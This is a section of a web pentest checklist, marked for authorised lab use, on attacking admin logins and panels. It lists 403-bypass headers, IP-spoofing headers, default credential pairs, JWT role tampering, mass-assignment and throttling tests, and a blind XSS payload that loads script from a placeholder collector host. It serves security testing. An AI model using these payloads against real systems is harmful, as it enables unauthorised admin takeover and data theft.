<!-- status: done -->
## WEB-FXN-09 · Admin login / panel {#web-fxn-09}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-IAM-03](#web-iam-03) · **🔧 Payload bank** [→24](#web-hunt-24) · [→37](#web-hunt-37) · **Checks** 11 (6×P1, 3×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Identity · staff/admin auth and the panel — comprehensive, step-by-step. Benign proof only. Default-credential checks use a single documented pair — never a brute. Tooling: Burp (Proxy/Repeater), a path/wordlist, your collector.

### Checks (priority order)

#### 🔴 **P1** Reach the panel as a normal / no user
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an admin UI exists and may rely on being unlinked rather than authorized.

1. Harvest admin paths from JS bundles, sitemap.xml, source maps, and 404-vs-403 diffs.
2. Request each directly, first unauthenticated, then with a low-priv session; GET before any action.
3. Try the admin API host directly (it's often less guarded than the UI).

~~~~text
PAYLOAD: /admin · /admin/api · /wp-admin/ · /administrator/ · /internal/
~~~~

**Confirm:** admin data/action is reachable without admin rights.  
**Escalate:** P1 privilege escalation.

#### 🔴 **P1** 403 / auth bypass to admin routes
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** admin routes return 403 to your session.

1. Run the 403-bypass tree in Repeater: rewrite headers, path tricks, method swap, and IP-spoof headers, one at a time.
2. Watch for a 200/different body on a route that was 403.

~~~~text
PAYLOAD: X-Original-URL: /admin · X-Rewrite-URL: /admin · /admin%2f · /./admin · /admin/. · /ADMIN · method POST→GET · X-Forwarded-For: 127.0.0.1
~~~~

**Confirm:** a bypass reaches a gated admin route.  
**Escalate:** privesc.

#### 🔴 **P1** Default / weak admin creds
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a vendor or custom admin login.

1. Fingerprint the product; try its ONE documented default pair.
2. Check first-run/setup pages that may still be open; grep JS, .git, and docs for seeded creds.
3. No brute — single documented attempts only.

~~~~text
PAYLOAD: admin/admin · admin/password (product-documented defaults)
~~~~

**Confirm:** a documented default logs into admin.  
**Escalate:** full admin.  Single documented pair only.

#### 🔴 **P1** Role / flag tampering to admin
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the role is client-influenced (JWT claim, cookie, request body).

1. Decode your JWT/cookie; flip role user→admin / is_admin false→true / add scopes.
2. If signed, test alg:none or a cracked HMAC secret to re-sign (JWT confusion — see the JWT page).
3. Validate an admin-only READ server-side with the tampered token.

~~~~text
PAYLOAD: JWT {"role":"admin"} · cookie is_admin=1 · body role=admin
~~~~

**Confirm:** a server endpoint honours the elevated role.

#### 🟠 **P2** Admin API not 2FA/SSO-gated
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** admin claims extra protection (2FA/SSO) that may gate only the UI.

1. Capture an admin API call; replay it with a low-priv or non-2FA token.
2. Apply the Login/2FA bypass techniques against the admin surface specifically.

~~~~text
PAYLOAD: low-priv token → does the admin API act?
~~~~

**Confirm:** an admin API acts without the claimed second factor.  
**Escalate:** admin takeover.

#### 🟠 **P2** IDOR / mass-assignment inside the panel
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** admin actions take object ids/bodies.

1. From whatever admin reach you have, test an admin action against another object's id (use your own test objects).
2. Inject privileged fields into admin create/update bodies.

~~~~text
PAYLOAD: admin action on {foreign_id} · inject {"role":"admin"}
~~~~

**Confirm:** an admin action crosses scope or grants privilege.  
**Escalate:** privesc / cross-tenant.

#### 🟠 **P2** Admin brute / lockout gaps
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** admin login throttling.

1. Baseline ~50 attempts for 429/lockout; test whether it keys on IP or account and whether resend resets it.
2. Prove the control is weak without running a real brute.

~~~~text
PAYLOAD: ~50 attempts → 429? · rotate X-Forwarded-For
~~~~

**Confirm:** the admin login lacks effective throttling.  
**Escalate:** brute → admin ATO.

#### 🟡 **P3** Stored / blind XSS in admin-rendered data
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** user-controlled data renders in the admin panel (support tickets, profiles, logs, User-Agent/Referer).

1. Plant a blind-XSS payload with a unique marker in a field an admin will view.
2. Use a self-hosted collector and wait for an admin to open the record.

~~~~text
PAYLOAD: profile/ticket field = '"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

**Confirm:** the collector fires in the admin panel context.  
**Escalate:** admin-panel XSS → full compromise.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop. Default-credential checks use a single documented pair — never a brute.

#### 🔴 **P1** Access-control bypass / forced browsing to admin · H1 #1219681 & #117862 (Mail.ru)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the admin UI relies on it being unlinked rather than a server-side role check.

1. Enumerate admin paths (/admin, /admin/, /manage, /internal); try case/encoding/trailing-slash and path-restriction tricks.
2. Call admin APIs directly with a low-priv session; check for missing authorization.

**Confirm:** an admin view/action returns data to a non-admin.  
**Impact:** unauthorized admin access.

#### 🔴 **P1** Default credentials on an admin/management dashboard · H1 #1417635 (8x8, Spring Boot Admin)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a framework admin console ships with a documented default login.

1. Fingerprint the console (Spring Boot Admin, Grafana, Jenkins, Tomcat Manager, etc.).
2. Try the single vendor-documented default pair once.

**Confirm:** the default pair authenticates.  
**Impact:** full admin.  One documented pair only — do not brute.
